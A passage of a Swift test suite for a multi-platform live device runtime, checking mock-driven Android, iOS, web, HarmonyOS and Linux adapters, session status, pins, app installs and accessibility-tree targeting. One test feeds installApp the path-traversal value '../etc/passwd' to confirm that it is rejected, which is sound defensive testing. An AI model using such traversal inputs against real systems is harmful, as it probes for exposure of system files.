                return RuntimeCommandOutput(exitCode: 0, stdoutString: "/opt/android/bin/\(spec.arguments.first ?? "adb")\n")
            }
            if spec.executable == "adb" && spec.arguments == ["devices"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "List of devices attached\n192.0.2.10:5555\tdevice\n")
            }
            if spec.executable == "emulator" && spec.arguments == ["-list-avds"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "")
            }
            return RuntimeCommandOutput(exitCode: 0, stdoutString: "ok\n")
        }
        let physicalOnlyAdapter = AndroidLiveAdapter(executor: physicalOnlyMock, bootTimeoutSeconds: 1.0, bootPollIntervalMilliseconds: 5)
        #expect(throws: LiveRuntimeError.self) {
            _ = try physicalOnlyAdapter.start(options: LiveStartOptions(posture: .phone))
        }
        #expect(throws: LiveRuntimeError.self) {
            _ = try physicalOnlyAdapter.capture(outputPath: capPath, session: nil)
        }
        #expect(throws: LiveRuntimeError.self) {
            _ = try physicalOnlyAdapter.input(action: .tap(x: 10, y: 10, target: nil), session: nil)
        }
        let stopReceipt = try physicalOnlyAdapter.stop(sessionId: "android-stale", host: nil)
        #expect(stopReceipt.ok == true)
        #expect(stopReceipt.commands.isEmpty)
        #expect(!physicalOnlyMock.executedSpecs.contains(where: { $0.arguments.contains("kill") }))

        // Case 4: Android SDK emulator binary locator avoids case-insensitive macOS APFS collision with HarmonyOS `Emulator`
        let located = AndroidLiveAdapter.locateLocalAndroidSDKEmulator(
            environment: ["ANDROID_HOME": "/opt/test-android-sdk"],
            homeDirectory: "/Users/example",
            isExecutable: { $0 == "/opt/test-android-sdk/emulator/emulator" }
        )
        #expect(located == "/opt/test-android-sdk/emulator/emulator")

        let shadowedMock = MockCommandExecutor { spec in
            if spec.executable == "which" {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "/usr/local/bin/\(spec.arguments.first ?? "emulator")\n")
            }
            if (spec.executable == "emulator" || spec.executable.hasSuffix("/emulator")) && spec.arguments == ["-version"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "HarmonyOS Emulator :6.1.1.200\n")
            }
            if spec.executable == "adb" && spec.arguments == ["devices"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "List of devices attached\n\n")
            }
            return RuntimeCommandOutput(exitCode: 0, stdoutString: "ok\n")
        }
        let shadowedProbe = AndroidLiveAdapter(executor: shadowedMock).probe(host: nil)
        let emuTool = shadowedProbe.tools.first(where: { $0.tool == "emulator" })
        #expect(emuTool?.available == false)
    }

    @Test("Wave 2 LiveSessionManager: fast/filtered status, shared pins CRUD/export, runners init/set, and multi-platform install")
    func wave2StatusPinsRunnersAndInstall() throws {
        let tmp = FileManager.default.temporaryDirectory
            .appendingPathComponent("faber-rt-wave2-\(UUID().uuidString)", isDirectory: true)
        defer { try? FileManager.default.removeItem(at: tmp) }
        try FileManager.default.createDirectory(at: tmp, withIntermediateDirectories: true)

        let configURL = tmp.appendingPathComponent("runners.json")
        let sessionsURL = tmp.appendingPathComponent("sessions.json")
        let stateURL = tmp.appendingPathComponent("live-wall-state.json")

        let mock = MockCommandExecutor { spec in
            if spec.executable == "which" {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "/usr/local/bin/\(spec.arguments.first ?? "tool")\n")
            }
            if spec.executable == "xcrun", spec.arguments.contains("list") {
                return RuntimeCommandOutput(
                    exitCode: 0,
                    stdoutString: #"{"devices":{"com.apple.CoreSimulator.SimRuntime.iOS-18-0":[{"udid":"SIM-BOOT-1","name":"iPhone 16","state":"Booted","isAvailable":true}]}}"#
                )
            }
            if spec.executable == "adb", spec.arguments == ["devices"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "List of devices attached\nemulator-5554\tdevice\n")
            }
            if spec.executable == "hdc", spec.arguments == ["list", "targets"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "127.0.0.1:5555\n")
            }
            if spec.executable == "sysctl" {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "1\n")
            }
            if spec.executable == "limactl" && spec.arguments.first == "list" {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "faber-linux\tRunning\taarch64\t4\t4GiB\t100GiB\n")
            }
            return RuntimeCommandOutput(exitCode: 0, stdoutString: "ok\n")
        }

        // 1. RunnerProfileRegistry initDefaultConfig + setProfile + inspectRunners
        _ = try RunnerProfileRegistry.initDefaultConfig(at: configURL, force: false)
        #expect(FileManager.default.fileExists(atPath: configURL.path))
        // Second init without force must fail clearly
        #expect(throws: LiveRuntimeError.self) {
            _ = try RunnerProfileRegistry.initDefaultConfig(at: configURL, force: false)
        }
        let updatedReg = try RunnerProfileRegistry.setProfile(
            platform: .windows,
            transport: .ssh,
            host: "win-lab",
            vmName: nil,
            device: "win11",
            enabled: true,
            notes: "Lab runner",
            at: configURL
        )
        #expect(updatedReg.profile(for: .windows).transport == .ssh)
        #expect(updatedReg.profile(for: .windows).host == "win-lab")

        let manager = LiveSessionManager(
            executor: mock,
            sessionsFileURL: sessionsURL,
            runnerRegistry: updatedReg,
            liveWallStateURL: stateURL
        )

        // 2. status(--no-probe) executes zero adapter probes and filters requested platforms
        let beforeCount = mock.executedSpecs.count
        let noProbe = try manager.status(platforms: [.web, .ios], probeAvailability: false)
        #expect(mock.executedSpecs.count == beforeCount)
        #expect(noProbe.capabilities.map(\.platform) == [.web, .ios])
        #expect(noProbe.capabilities.allSatisfy { $0.notes == "Probe skipped (--no-probe)." })

        // status(fast: true) skips SSH hosts (windows) while probing local platforms (web)
        let fastStatus = try manager.status(platforms: [.web, .windows], probeAvailability: true, fast: true)
        let winCap = try #require(fastStatus.capabilities.first { $0.platform == .windows })
        #expect(winCap.notes == "Remote SSH probe skipped (--fast).")
        #expect(fastStatus.capabilities.contains { $0.platform == .web })

        // 3. Shared pins add/list/export/clear persisted in live-wall-state.json
        let added = try manager.addPin(
            platform: .ios,
            normalizedX: 0.25,
            normalizedY: 0.8,
            note: "Button clipped",
            routeId: "settings",
            fixture: "Populated",
            theme: .dark,
            posture: .phone
        )
        #expect(added.issueCount == 1)
        let exportedMD = manager.exportPins(app: "Mochie", platform: .ios, format: .markdown)
        #expect(exportedMD.contains("Button clipped"))
        #expect(exportedMD.contains("settings"))
        let exportedJSON = manager.exportPins(app: "Mochie", platform: .ios, format: .json)
        #expect(exportedJSON.contains("\"platform\" : \"ios\""))
        let cleared = try manager.clearPins(platform: .ios)
        #expect(cleared.issueCount == 0)

        // 4. installApp builds deterministic commands for iOS, Android, HarmonyOS, and Linux & rejects traversal/unsupported platforms
        let iosInstall = try manager.installApp(platform: .ios, appPath: "/tmp/Build/Mochie.app")
        #expect(iosInstall.commands.first?.contains("xcrun simctl install") == true)
        #expect(iosInstall.commands.first?.contains("/tmp/Build/Mochie.app") == true)

        let androidInstall = try manager.installApp(platform: .android, appPath: "/tmp/Build/app-debug.apk")
        #expect(androidInstall.commands.first?.contains("adb") == true)
        #expect(androidInstall.commands.first?.contains("install -r /tmp/Build/app-debug.apk") == true)

        let harmonyInstall = try manager.installApp(platform: .harmony, appPath: "/tmp/Build/entry.hap")
        #expect(harmonyInstall.commands.first?.contains("hdc") == true)
        #expect(harmonyInstall.commands.first?.contains("install /tmp/Build/entry.hap") == true)

        let linuxInstall = try manager.installApp(platform: .linux, appPath: "/tmp/Build/mochie-linux")
        #expect(linuxInstall.commands.count == 2)
        #expect(linuxInstall.commands[0].contains("limactl shell faber-linux -- mkdir -p /tmp/faber-install"))
        #expect(linuxInstall.commands[1].contains("limactl copy /tmp/Build/mochie-linux faber-linux:/tmp/faber-install/"))

        #expect(throws: LiveRuntimeError.self) {
            _ = try manager.installApp(platform: .ios, appPath: "../etc/passwd")
        }
        #expect(throws: LiveRuntimeError.self) {
            _ = try manager.installApp(platform: .web, appPath: "/tmp/index.html")
        }
    }

    // MARK: - Wave 3 Cross-Platform AX Tree, Semantic Target, Web Daemon, iOS WDA/Tablet & Runtime Depth

    @Test("Wave 3: LiveAXNode semantic findTarget priority, centerPoint, and depth clipping")
    func wave3LiveAXNodeFindTargetAndClipping() {
        let hiddenExact = LiveAXNode(
            automationId: "login_btn",
            name: "Sign In",
            controlType: "button",
            bounds: LiveAXBounds(x: 0, y: 0, width: 0, height: 0),
            isEnabled: true,
            hasKeyboardFocus: false
        )
        let androidSuffixBtn = LiveAXNode(
            automationId: "im.mochie.app:id/login_btn",
            name: "Continue",
            controlType: "android.widget.Button",
            bounds: LiveAXBounds(x: 40, y: 200, width: 200, height: 60),
            isEnabled: true,
            hasKeyboardFocus: false
        )
        let deepLeaf = LiveAXNode(
            automationId: "deep_badge",
            name: "Badge",
            controlType: "text",
            bounds: LiveAXBounds(x: 10, y: 10, width: 20, height: 20),
            isEnabled: true,
            hasKeyboardFocus: false
        )
        let container = LiveAXNode(
            automationId: "auth_card",
            name: "Sign In",
            controlType: "group",
            bounds: LiveAXBounds(x: 0, y: 100, width: 390, height: 400),
            isEnabled: true,
            hasKeyboardFocus: false,
            children: [hiddenExact, androidSuffixBtn, deepLeaf]
        )

        // Exact resource-id suffix beats invisible exact ID and container name
        let resolvedBySuffix = container.findTarget("login_btn")
        #expect(resolvedBySuffix?.automationId == "im.mochie.app:id/login_btn")
        #expect(resolvedBySuffix?.bounds.centerPoint.x == 140)
        #expect(resolvedBySuffix?.bounds.centerPoint.y == 230)

        // Exact name matches when ID doesn't
        let resolvedByName = container.findTarget("Continue")
        #expect(resolvedByName?.automationId == "im.mochie.app:id/login_btn")

        // Depth clipping truncates children at maxDepth == 1
        let clipped = container.clipped(toMaxDepth: 1)
        #expect(clipped.children.isEmpty)
        let depth2 = container.clipped(toMaxDepth: 2)
        #expect(depth2.children.count == 3)
    }

    @Test("Wave 3: WebLiveAdapter persistent daemon config, webkit/scroll payload, parseAXTreeJSON, and stop cleanup")
    func wave3WebPlaywrightDaemonConfigAndAXTree() throws {
        let tmpDaemon = FileManager.default.temporaryDirectory
            .appendingPathComponent("faber-web-daemon-\(UUID().uuidString)", isDirectory: true)
        defer { try? FileManager.default.removeItem(at: tmpDaemon) }
        try FileManager.default.createDirectory(at: tmpDaemon, withIntermediateDirectories: true)

        let fakeAXJSON = #"{"automationId":"main-root","name":"Home","controlType":"main","bounds":{"x":0,"y":0,"width":1440,"height":900},"isEnabled":true,"hasKeyboardFocus":false,"children":[{"automationId":"cta","name":"Get Started","controlType":"button","bounds":{"x":120,"y":300,"width":180,"height":44},"isEnabled":true,"hasKeyboardFocus":true,"children":[]}]}"#
        let mock = MockCommandExecutor { spec in
            if spec.executable == "which" {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "/usr/local/bin/\(spec.arguments.first ?? "node")\n")
            }
            if spec.executable == "node" && spec.arguments.contains("-e") {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: fakeAXJSON + "\n")
            }
            return RuntimeCommandOutput(exitCode: 0)
        }

        let adapter = WebLiveAdapter(
            executor: mock,
            daemonDirectory: tmpDaemon,
            usePersistentDaemon: true
        )

        let scrollSpec = try adapter.buildPlaywrightActionCommand(
            url: "https://app.mochie.cn",
            theme: .dark,
            viewportWidth: 1280,
            viewportHeight: 800,
            browser: "webkit",
            actionPayload: ["kind": "scroll", "scrollY": "480", "target": "#feed"],
            outputPath: nil,
            host: nil
        )
        let cfgJSON = scrollSpec.arguments.last ?? ""
        #expect(cfgJSON.contains("\"browser\":\"webkit\""))
        #expect(cfgJSON.contains("\"persistent\":true"))
        #expect(cfgJSON.contains("\"kind\":\"scroll\""))
        #expect(cfgJSON.contains("\"scrollY\":\"480\""))
        #expect(cfgJSON.replacingOccurrences(of: "\\/", with: "/").contains(tmpDaemon.path))

        let webSession = LiveSession(
            sessionId: "web-w3",
            platform: .web,
            device: "webkit",
            posture: .desktop,
            host: "local",
            status: "running",
            startedAt: "2026-12-16T00:00:00Z",
            metadata: ["currentURL": "https://app.mochie.cn", "browser": "webkit"]
        )
        let axReceipt = try adapter.axTree(maxDepth: 2, session: webSession)
        #expect(axReceipt.ok)
        #expect(axReceipt.platform == .web)
        #expect(axReceipt.process == "webkit")
        #expect(axReceipt.tree.findTarget("Get Started")?.bounds.centerPoint.x == 210)

        // Write a non-live stale daemon.json state file and verify `stop` removes it cleanly.
        let stateFile = tmpDaemon.appendingPathComponent("daemon.json")
        try Data(#"{"pid":999999,"port":45123,"token":"test"}"#.utf8).write(to: stateFile)
        #expect(FileManager.default.fileExists(atPath: stateFile.path))
        let stopReceipt = try adapter.stop(sessionId: "web-w3", host: nil)
        #expect(stopReceipt.ok)
        #expect(!FileManager.default.fileExists(atPath: stateFile.path))

        // Behavioral persistent daemon lifecycle test using an isolated fake playwright module via NODE_PATH
        let realExec = ProcessCommandExecutor()
        if let nodeProbe = try? realExec.execute(RuntimeCommandSpec(executable: "which", arguments: ["node"])),
           nodeProbe.exitCode == 0 {
            let liveDaemonDir = tmpDaemon.appendingPathComponent("live-ipc", isDirectory: true)
            let nodeModulesDir = tmpDaemon.appendingPathComponent("node_modules/playwright", isDirectory: true)
            try FileManager.default.createDirectory(at: nodeModulesDir, withIntermediateDirectories: true)
            let statsLog = tmpDaemon.appendingPathComponent("pw-stats.log")
            let pwShim = """
            const fs = require('fs');
            const png = Buffer.from([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, 0x00, 0x00, 0x00, 0x0D]);
            const logPath = \(String(reflecting: statsLog.path));
            function record(evt) { fs.appendFileSync(logPath, evt + '\\n'); }
            module.exports = {
              chromium: {
                executablePath: () => '/mock/chromium',
                launch: async () => {
                  record('launch:' + process.pid);
                  return {
                    isConnected: () => true,
                    newContext: async () => ({
                      newPage: async () => ({
                        goto: async (u) => { record('goto:' + u); },
                        url: () => 'https://app.mochie.cn/',
                        waitForLoadState: async () => {},
                        waitForTimeout: async () => {},
                        screenshot: async ({ path }) => { fs.writeFileSync(path, png); },
                        evaluate: async () => ({ automationId: 'root', name: 'Live', controlType: 'main', bounds: { x: 0, y: 0, width: 1280, height: 800 }, isEnabled: true, hasKeyboardFocus: false, children: [] })
                      }),
                      close: async () => {}
                    }),
                    close: async () => {}
                  };
                }
              }
            };
            """
            try Data(pwShim.utf8).write(to: nodeModulesDir.appendingPathComponent("index.js"))

            let liveAdapter = WebLiveAdapter(executor: realExec, daemonDirectory: liveDaemonDir, usePersistentDaemon: true)
            let shot1 = tmpDaemon.appendingPathComponent("shot1.png")
            let shot2 = tmpDaemon.appendingPathComponent("shot2.png")

            func runNodeWithMockPW(_ spec: RuntimeCommandSpec) throws {
                let proc = Process()
                proc.executableURL = URL(fileURLWithPath: "/usr/bin/env")
                proc.arguments = ["NODE_PATH=\(tmpDaemon.appendingPathComponent("node_modules").path)", spec.executable] + spec.arguments
                let errPipe = Pipe()
                proc.standardError = errPipe
                try proc.run()
                proc.waitUntilExit()
                let errText = String(data: errPipe.fileHandleForReading.readDataToEndOfFile(), encoding: .utf8) ?? ""
                #expect(proc.terminationStatus == 0, "node daemon IPC failed: \(errText)")
            }

            let cap1 = try liveAdapter.buildPlaywrightActionCommand(
                url: "https://app.mochie.cn",
                theme: .light,
                viewportWidth: 1280,
                viewportHeight: 800,
                actionPayload: ["kind": "capture"],
                outputPath: shot1.path,
                host: nil
            )
            let cap2 = try liveAdapter.buildPlaywrightActionCommand(
                url: "https://app.mochie.cn",
                theme: .light,
                viewportWidth: 1280,
                viewportHeight: 800,
                actionPayload: ["kind": "capture"],
                outputPath: shot2.path,
                host: nil
            )
            defer { _ = try? liveAdapter.stop(sessionId: "web-live-ipc", host: nil) }

            try runNodeWithMockPW(cap1)
            #expect(FileManager.default.fileExists(atPath: liveDaemonDir.appendingPathComponent("faber-web-daemon.cjs").path))
            let liveStateURL = liveDaemonDir.appendingPathComponent("daemon.json")
            let info1Data = try Data(contentsOf: liveStateURL)
            let info1 = try JSONSerialization.jsonObject(with: info1Data) as? [String: Any]
            let pid1 = info1?["pid"] as? Int

            try runNodeWithMockPW(cap2)
            let info2Data = try Data(contentsOf: liveStateURL)
            let info2 = try JSONSerialization.jsonObject(with: info2Data) as? [String: Any]
            let pid2 = info2?["pid"] as? Int

            #expect(pid1 != nil && pid1 == pid2)
            #expect(FileManager.default.fileExists(atPath: shot1.path))
            #expect(FileManager.default.fileExists(atPath: shot2.path))

            let lines = (try String(contentsOf: statsLog, encoding: .utf8)).split(whereSeparator: \.isNewline).map(String.init)
            #expect(lines.filter { $0.hasPrefix("launch:") }.count == 1)
            #expect(lines.filter { $0.hasPrefix("goto:") }.count == 1)

            _ = try liveAdapter.stop(sessionId: "web-live-ipc", host: nil)
            #expect(!FileManager.default.fileExists(atPath: liveStateURL.path))
        }
    }

    @Test("Wave 3: IOSLiveAdapter tablet iPad selection, zero-idb WDA HTTP transport fallback, and IDB/WDA parsers")
    func wave3IOSPadSelectionAndWDAFallback() throws {
        let simctlAvailableJSON = Data("""
        {
          "devices": {
            "com.apple.CoreSimulator.SimRuntime.iOS-19-0": [
              {"udid": "IPHONE-19-UDID", "name": "iPhone 17 Pro", "state": "Shutdown", "isAvailable": true},
              {"udid": "IPAD-19-UDID", "name": "iPad Pro 13-inch (M5)", "state": "Shutdown", "isAvailable": true}
            ]
          }
        }
        """.utf8)
        #expect(IOSLiveAdapter.selectNewestAvailableSimulatorUDID(from: simctlAvailableJSON, preferIPad: false) == "IPHONE-19-UDID")
        #expect(IOSLiveAdapter.selectNewestAvailableSimulatorUDID(from: simctlAvailableJSON, preferIPad: true) == "IPAD-19-UDID")

        // Verify IDB array & NDJSON plus WDA /source parsers
        let idbNDJSON = Data("""
        {"AXUniqueId":"tab_home","AXLabel":"Home","type":"Button","frame":{"x":0,"y":760,"width":130,"height":49},"enabled":true}
        {"AXUniqueId":"tab_settings","AXLabel":"Settings","type":"Button","frame":{"x":260,"y":760,"width":130,"height":49},"enabled":true}
        """.utf8)
        let idbTree = try IOSLiveAdapter.parseIDBAXJSON(idbNDJSON, maxDepth: 4)
        #expect(idbTree.findTarget("tab_settings")?.bounds.centerPoint.x == 325)

        let wdaSourcePayload = Data("""
        {
          "value": {
            "type": "XCUIElementTypeApplication",
            "name": "Mochie",
            "label": "Mochie",
            "rect": {"x": 0, "y": 0, "width": 390, "height": 844},
            "isEnabled": true,
            "children": [
              {
                "type": "XCUIElementTypeButton",
                "name": "auth_submit",
                "label": "Sign In",
                "rect": {"x": 30, "y": 400, "width": 330, "height": 50},
                "isEnabled": true,
                "isFocused": false,
                "children": []
              }
            ]
          }
        }
        """.utf8)
        let wdaParsed = try IOSLiveAdapter.parseWDASourceJSON(wdaSourcePayload, maxDepth: 4)
        #expect(wdaParsed.findTarget("auth_submit")?.bounds.centerPoint.y == 425)

        // Exercise tablet startup + zero-idb WDA transport fallback for tap, type, swipe, key, and axTree
        final class WDAState: @unchecked Sendable {
            var booted = false
            var requests: [(method: String, path: String, query: String?)] = []
        }
        let state = WDAState()
        let mock = MockCommandExecutor { spec in
            if spec.executable == "which" {
                let tool = spec.arguments.first ?? ""
                if tool == "idb" {
                    return RuntimeCommandOutput(exitCode: 1, stdoutString: "", stderrString: "idb not found\n")
                }
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "/usr/bin/\(tool)\n")
            }
            if spec.executable == "xcrun" && spec.arguments.prefix(4) == ["simctl", "list", "devices", "booted"] {
                let payload = state.booted
                    ? #"{"devices":{"com.apple.CoreSimulator.SimRuntime.iOS-19-0":[{"udid":"IPAD-19-UDID","name":"iPad Pro 13-inch (M5)","state":"Booted","isAvailable":true}]}}"#
                    : #"{"devices":{}}"#
                return RuntimeCommandOutput(exitCode: 0, stdoutString: payload)
            }
            if spec.executable == "xcrun" && spec.arguments.prefix(4) == ["simctl", "list", "devices", "available"] {
                return RuntimeCommandOutput(exitCode: 0, stdout: simctlAvailableJSON, stderr: Data())
            }
            if spec.executable == "xcrun" && spec.arguments.prefix(2) == ["simctl", "boot"] {
                state.booted = true
                return RuntimeCommandOutput(exitCode: 0)
            }
            return RuntimeCommandOutput(exitCode: 0)
        }

        let adapter = IOSLiveAdapter(executor: mock) { method, url, _ in
            state.requests.append((method, url.path, url.query))
            if url.path.hasSuffix("/status") {
                return (200, Data(#"{"value":{"ready":true}}"#.utf8))
            }
            if url.path == "/session" && method == "POST" {
                return (200, Data(#"{"sessionId":"wda-sess-1"}"#.utf8))
            }
            if url.path.hasSuffix("/source") {
                return (200, wdaSourcePayload)
            }
            return (200, Data(#"{"value":null}"#.utf8))
        }

        let started = try adapter.start(options: LiveStartOptions(posture: .tablet))
        #expect(started.device == "IPAD-19-UDID")

        let session = LiveSession(
            sessionId: started.sessionId,
            platform: .ios,
            device: started.device,
            posture: .tablet,
            host: started.host,
            status: started.status,
            startedAt: started.startedAt,
            metadata: ["wdaURL": "http://127.0.0.1:8100"]
        )

        _ = try adapter.input(action: .tap(x: 120, y: 340, target: nil), session: session)
        _ = try adapter.input(action: .type(text: "hello", target: nil), session: session)
        _ = try adapter.input(action: .swipe(x1: 10, y1: 400, x2: 10, y2: 100, durationMs: 250), session: session)
        _ = try adapter.input(action: .key(name: "home"), session: session)
        let ax = try adapter.axTree(maxDepth: 4, allowHostWindow: false, session: session)

        #expect(ax.tree.findTarget("Sign In")?.automationId == "auth_submit")
        #expect(state.requests.contains { $0.method == "POST" && $0.path == "/session/wda-sess-1/wda/tap" })
        #expect(state.requests.contains { $0.method == "POST" && $0.path == "/session/wda-sess-1/wda/keys" })
        #expect(state.requests.contains { $0.method == "POST" && $0.path == "/session/wda-sess-1/wda/dragfromtoforduration" })
        #expect(state.requests.contains { $0.method == "POST" && $0.path == "/session/wda-sess-1/wda/pressButton" })
        #expect(state.requests.contains { $0.method == "GET" && $0.path == "/source" && $0.query == "format=json" })
    }

    @Test("Wave 3: AndroidLiveAdapter multi-display screencap, uiautomator AX target tap, and AX flow assertions")
    func wave3AndroidDisplayAndUIAutomatorAXTarget() throws {
        let tmp = FileManager.default.temporaryDirectory
            .appendingPathComponent("faber-w3-android-\(UUID().uuidString)", isDirectory: true)
        defer { try? FileManager.default.removeItem(at: tmp) }
        try FileManager.default.createDirectory(at: tmp, withIntermediateDirectories: true)

        let pngHeader = Data(base64Encoded: "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=")!
        let uiDumpXML = """
        <?xml version='1.0' encoding='UTF-8' standalone='yes' ?>
        <hierarchy rotation="0">
          <node index="0" text="" resource-id="" class="android.widget.FrameLayout" enabled="true" focused="false" bounds="[0,0][1080,2400]">
            <node index="1" text="Sign In" resource-id="com.demo:id/login_btn" class="android.widget.Button" enabled="true" focused="false" bounds="[20,40][220,140]" />
          </node>
        </hierarchy>
        """

        let bounds = AndroidLiveAdapter.parseUIAutomatorBounds("[20,40][220,140]")
        #expect(bounds == LiveAXBounds(x: 20, y: 40, width: 200, height: 100))

        let mock = MockCommandExecutor { spec in
            if spec.executable == "which" {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "/usr/local/bin/\(spec.arguments.first ?? "adb")\n")
            }
            if spec.executable == "adb" && spec.arguments == ["devices"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "List of devices attached\nfold-1\tdevice\n")
            }
            if spec.executable == "adb" && spec.arguments.contains("screencap") {
                return RuntimeCommandOutput(exitCode: 0, stdout: pngHeader, stderr: Data())
            }
            if spec.executable == "adb" && spec.arguments.contains(where: { $0.contains("uiautomator dump") }) {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: uiDumpXML)
            }
            return RuntimeCommandOutput(exitCode: 0)
        }

        let androidAdapter = AndroidLiveAdapter(executor: mock)
        let displaySpec = try androidAdapter.buildScreencapCommand(device: "fold-1", displayId: 1, host: nil)
        #expect(displaySpec.arguments == ["-s", "fold-1", "exec-out", "screencap", "-p", "-d", "1"])
        #expect(throws: LiveRuntimeError.self) {
            _ = try androidAdapter.buildScreencapCommand(device: "fold-1", displayId: -1, host: nil)
        }

        let manager = LiveSessionManager(
            executor: mock,
            sessionsFileURL: tmp.appendingPathComponent("sessions.json"),
            liveWallStateURL: tmp.appendingPathComponent("wall.json")
        )
        _ = try manager.start(platform: .android, options: LiveStartOptions(device: "fold-1", posture: .unfolded))
        let tapReceipt = try manager.input(
            platform: .android,
            action: .tap(x: nil, y: nil, target: "login_btn"),
            device: "fold-1"
        )
        #expect(tapReceipt.ok)
        #expect(tapReceipt.commands.contains(where: { $0.contains("input tap 120 90") }))

        let manifest = RouteManifest(
            version: "1.0",
            app: "Demo",
            deepLinkScheme: "demo",
            routes: [
                RouteDefinition(id: "login", title: "Login", group: "Auth", deepLink: "demo://login", fixtures: [], platforms: [.android]),
            ],
            flows: [
                RouteFlow(
                    id: "android-ax-flow",
                    title: "Android AX Flow",
                    steps: [
                        RouteFlowStep(
                            fromRoute: "login",
                            action: RouteFlowAction(kind: .tap, target: "login_btn"),
                            toRoute: "login",
                            assertions: [
                                "Sign In.visible == true",
                                "com.demo:id/login_btn.enabled == true",
                            ]
                        ),
                    ]
                ),
            ]
        )
        let flowReport = try manager.runFlow(
            manifest: manifest,
            flowId: "android-ax-flow",
            platform: .android,
            outputDirectory: tmp.appendingPathComponent("flow-out"),
            device: "fold-1",
            verifyVisual: false
        )
        #expect(flowReport.ok == true)
        #expect(flowReport.steps.first?.assertionResults?.count == 2)
        #expect(flowReport.steps.first?.assertionResults?.allSatisfy(\.passed) == true)
    }

    @Test("Wave 3: HarmonyOSLiveAdapter hdc file recv capture, uitest dumpLayout axTree, and click-before-type")
    func wave3HarmonyRecvCaptureAndUITestAX() throws {
        let tmp = FileManager.default.temporaryDirectory
            .appendingPathComponent("faber-w3-harmony-\(UUID().uuidString)", isDirectory: true)
        defer { try? FileManager.default.removeItem(at: tmp) }
        try FileManager.default.createDirectory(at: tmp, withIntermediateDirectories: true)

        let validPNG = Data([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, 0x00, 0x00, 0x00, 0x0D])
        let harmonyLayoutJSON = """
        {
          "attributes": {"id": "root", "type": "Column", "bounds": "[0,0][1200,2600]", "enabled": "true"},
          "children": [
            {"attributes": {"id": "search_box", "text": "Search", "type": "TextInput", "bounds": "[60,120][660,220]", "enabled": "true", "focused": "false"}, "children": []}
          ]
        }
        """

        let mock = MockCommandExecutor { spec in
            if spec.executable == "which" {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "/usr/local/bin/\(spec.arguments.first ?? "hdc")\n")
            }
            if spec.executable == "hdc" && spec.arguments == ["list", "targets"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "127.0.0.1:5555\n")
            }
            if spec.executable == "hdc" && spec.arguments.contains("file") && spec.arguments.contains("recv") {
                if let outPath = spec.arguments.last {
                    try? validPNG.write(to: URL(fileURLWithPath: outPath))
                }
                return RuntimeCommandOutput(exitCode: 0)
            }
            if spec.executable == "hdc" && spec.arguments.contains(where: { $0.contains("uitest dumpLayout") }) {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: harmonyLayoutJSON)
            }
            return RuntimeCommandOutput(exitCode: 0)
        }

        let adapter = HarmonyOSLiveAdapter(executor: mock)
        let recvCmd = try adapter.buildFileRecvCommand(
            target: "127.0.0.1:5555",
            remotePath: "/data/local/tmp/shot.png",
            localPath: "/tmp/shot.png",
            host: nil
        )
        #expect(recvCmd.arguments == ["-t", "127.0.0.1:5555", "file", "recv", "/data/local/tmp/shot.png", "/tmp/shot.png"])

        let session = LiveSession(
            sessionId: "harmony-w3",
            platform: .harmony,
            device: "127.0.0.1:5555",
            posture: .phone,
            host: "local",
            status: "running",
            startedAt: "2026-12-16T00:00:00Z",
            metadata: [:]
        )

        let shotOut = tmp.appendingPathComponent("harmony.png").path
        let cap = try adapter.capture(outputPath: shotOut, session: session)
        #expect(cap.ok)
        #expect(cap.bytes == validPNG.count)
        #expect(mock.executedSpecs.contains { $0.executable == "hdc" && $0.arguments.contains("rm") })

        let ax = try adapter.axTree(maxDepth: 4, session: session)
        #expect(ax.ok)
        #expect(ax.tree.findTarget("search_box")?.bounds.centerPoint.x == 360)

        let typeReceipt = try adapter.input(action: .type(text: "faber", target: "search_box"), session: session)
        #expect(typeReceipt.ok)
        #expect(typeReceipt.commands.contains { $0.contains("uitest uiInput click 360 170") })
        #expect(typeReceipt.commands.contains { $0.contains("uitest uiInput inputText 360 170 'faber'") })
    }

    @Test("HarmonyOSLiveAdapter filters [W]/[E]/[I]/[D]/Fail/[Empty] log lines from hdc list targets and snapshot stdout")
    func harmonyHDCListTargetsFiltersDiagnosticLogLines() throws {
        // 1. Direct unit checks on parseHDCTargets
        let mixedOutput = """
        [W][2026-12-17 18:41:31] FreeChannelContinue handle->data is nullptr\r
        [E][2026-12-17 18:41:31] SomeChannel error\r
        [I][2026-12-17 18:41:31] Connect daemon\r
        [D][2026-12-17 18:41:31] Debug trace\r
        [Empty]\r
        Fail to connect daemon\r
        Error: transport closed\r
        127.0.0.1:5555\r
        2LQ0224101001234\r
        127.0.0.1:5555\r
        """
        #expect(HarmonyOSLiveAdapter.parseHDCTargets(mixedOutput) == ["127.0.0.1:5555", "2LQ0224101001234"])
        #expect(HarmonyOSLiveAdapter.parseHDCTargets("[Empty]\r\n").isEmpty)
        #expect(HarmonyOSLiveAdapter.parseHDCTargets("[W][2026-12-17 18:41:31] FreeChannelContinue handle->data is nullptr\n").isEmpty)
        #expect(HarmonyOSLiveAdapter.parseHDCTargets("[W][2026-12-17 18:41:31] FreeChannelContinue handle->data is nullptr\n[Empty]\n").isEmpty)

        // 2. End-to-end probe -> start -> capture with mixed [W] warning + real target + [W] prefix on snapshot stdout
